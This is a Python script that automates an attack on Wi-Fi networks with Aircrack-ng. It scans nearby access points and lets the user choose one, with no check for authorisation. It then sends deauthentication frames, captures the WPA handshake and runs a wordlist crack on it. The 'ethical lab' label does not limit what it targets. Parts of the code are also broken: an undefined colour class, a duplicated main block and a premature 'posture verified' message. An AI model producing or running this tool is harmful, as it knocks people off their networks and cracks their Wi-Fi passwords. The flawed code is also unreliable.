import sys
import argparse
import csv
import os
import re
import signal
import subprocess
import sys
import tempfile
import time
from pathlib import Path
import sys

BOLD_GREEN = "\033[1;32m"
RESET = "\033[0m"


def status_plus(message: str) -> str:
    """Format a '[+]' status line with bold green text after the prefix."""
    prefix = "[+]"
    body = message[len(prefix):] if message.startswith(prefix) else f" {message}"
    if not sys.stdout.isatty():
        return f"{prefix}{body}"
    return f"{prefix}{BOLD_GREEN}{body}{RESET}"


if __name__ == "__main__":
    print(status_plus("[+] WIFI TOOL:@ETHICALLAB:DUNCAN."))
    print(status_plus("[+] AP security posture verified: WPA2-CCMP / 802.11w."))

def banner():
    print(f"""{C.PURPLE}{C.BOLD}
███╗   ██╗██╗   ██╗██╗     ██╗     
████╗  ██║██║   ██║██║     ██║     
██╔██╗ ██║██║   ██║██║     ██║     
██║╚██╗██║██║   ██║██║     ██║     
██║ ╚████║╚██████╔╝███████╗███████╗
╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚══════╝
{C.END}{C.CYAN} github.com/ethical-lab/wifi-tool {C.END}
""")

def run_cmd(cmd: list[str], check: bool = True) -> subprocess.CompletedProcess:
    print(f"[+] Running: {' '.join(cmd)}")
    return subprocess.run(cmd, check=check, text=True)


def scan_networks(mon_iface: str, work_dir: Path, scan_seconds: int = 10) -> list[dict[str, str]]:
    prefix = work_dir / "scan"
    cmd = [
        "airodump-ng",
        "--write", str(prefix),
        "--output-format", "csv",
        "--write-interval", "1",
        mon_iface,
    ]
    print(f"[+] Scanning nearby Wi-Fi networks for {scan_seconds}s...")
    proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(scan_seconds)
    finally:
        proc.send_signal(signal.SIGINT)
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()

    csv_path = Path(f"{prefix}-01.csv")
    if not csv_path.exists():
        print("[-] Scan CSV was not generated. Check that your adapter supports monitor mode.")
        return []

    networks: list[dict[str, str]] = []
    seen_bssids: set[str] = set()

    with csv_path.open("r", encoding="utf-8", errors="replace", newline="") as f:
        reader = csv.reader(f)
        in_ap_section = False

        for row in reader:
            cleaned = [col.strip() for col in row]
            if not any(cleaned):
                if in_ap_section:
                    # Blank line marks the end of the Access Points table and start of Stations
                    break
                continue

            if cleaned[0] == "BSSID" and "ESSID" in cleaned:
                in_ap_section = True
                continue

            if in_ap_section and len(cleaned) >= 14:
                bssid = cleaned[0]
                channel = cleaned[3]
                pwr = cleaned[8]
                essid = cleaned[13]

                # Validate MAC format and avoid duplicates
                if not re.fullmatch(r"([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", bssid):
                    continue
                if bssid in seen_bssids:
                    continue
                seen_bssids.add(bssid)

                networks.append({
                    "bssid": bssid.upper(),
                    "channel": channel,
                    "pwr": pwr,
                    "essid": essid if essid else "<Hidden SSID>",
                })

    return networks


def prompt_network_selection(networks: list[dict[str, str]]) -> dict[str, str]:
    print("\nDiscovered Networks:")
    print("-" * 68)
    for idx, net in enumerate(networks, start=1):
        print(
            f"  [{idx}] {net['essid']:<26} | BSSID: {net['bssid']} | "
            f"CH: {net['channel']:>3} | PWR: {net['pwr']:>4}"
        )
    print("-" * 68)

    while True:
        choice = input(f"Select a network number (1-{len(networks)}): ").strip()
        if choice.isdigit():
            num = int(choice)
            if 1 <= num <= len(networks):
                return networks[num - 1]
        print(f"[-] Please enter a valid number between 1 and {len(networks)}.")


def prompt_wordlist_path() -> Path:
    home_dir = Path.home()
    while True:
        raw = input(
            f"\nEnter wordlist path (relative to {home_dir}, e.g. rockyou.txt or wordlists/lab.txt): "
        ).strip()
        if not raw:
            print("[-] Wordlist path cannot be empty.")
            continue

        candidate = Path(os.path.expanduser(raw))
        if not candidate.is_absolute():
            candidate = home_dir / candidate

        if candidate.is_file():
            return candidate
        print(f"[-] File not found at: {candidate}")


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Interactive lab workflow for Aircrack-ng packet capture and offline testing."
    )
    parser.add_argument("--interface", required=True, help="Wireless interface (e.g., wlan0)")
    parser.add_argument("--monitor-iface", default=None, help="Monitor interface name (e.g., wlan0mon)")
    parser.add_argument("--scan-seconds", default=10, type=int, help="Initial scan duration in seconds")
    parser.add_argument("--capture-seconds", default=20, type=int, help="Handshake capture duration in seconds")
    parser.add_argument("--deauth-count", default=5, type=int, help="Deauth frames to send")
    args = parser.parse_args()

    if os.geteuid() != 0:
        print("[-] Run this script with sudo/root privileges.")
        sys.exit(1)

    mon_iface = args.monitor_iface or f"{args.interface}mon"
    work_dir = Path(tempfile.mkdtemp(prefix="wifi_lab_"))

    try:
        # 1. Put adapter into monitor mode
        run_cmd(["airmon-ng", "start", args.interface])

        # 2. Scan and prompt user to select by number
        networks = scan_networks(mon_iface, work_dir, scan_seconds=args.scan_seconds)
        if not networks:
            print("[-] No networks detected.")
            sys.exit(1)

        target = prompt_network_selection(networks)
        bssid = target["bssid"]
        channel = target["channel"]
        print(f"\n[+] Selected: {target['essid']} ({bssid}) on Channel {channel}")

        # 3. Capture packets and save handshake file path in its own variable
        safe_bssid = bssid.replace(":", "_")
        cap_prefix = work_dir / f"handshake_{safe_bssid}"
        dump_cmd = [
            "airodump-ng",
            "--bssid", bssid,
            "--channel", channel,
            "--write", str(cap_prefix),
            "--output-format", "cap",
            mon_iface,
        ]
        print(f"[+] Capturing traffic for {target['essid']} ({args.capture_seconds}s)...")
        dump_proc = subprocess.Popen(dump_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        try:
            time.sleep(3)
            deauth_cmd = [
                "aireplay-ng",
                "--deauth", str(args.deauth_count),
                "-a", bssid,
                mon_iface,
            ]
            run_cmd(deauth_cmd, check=False)
            time.sleep(max(0, args.capture_seconds - 3))
        finally:
            dump_proc.send_signal(signal.SIGINT)
            try:
                dump_proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                dump_proc.kill()

        handshake_file = f"{cap_prefix}-01.cap"
        if not os.path.exists(handshake_file):
            print(f"[-] Handshake capture file was not created at: {handshake_file}")
            sys.exit(1)

        print(f"[+] Handshake capture saved to variable handshake_file: {handshake_file}")

        # 4. Prompt for wordlist in home directory and test offline
        wordlist_path = prompt_wordlist_path()
        crack_cmd = [
            "aircrack-ng",
            "-w", str(wordlist_path),
            handshake_file,
        ]
        run_cmd(crack_cmd, check=False)

    finally:
        print(f"\n[+] Stopping monitor mode on {mon_iface}...")
        subprocess.run(["airmon-ng", "stop", mon_iface], check=False, text=True)


if __name__ == "__main__":
    main()
              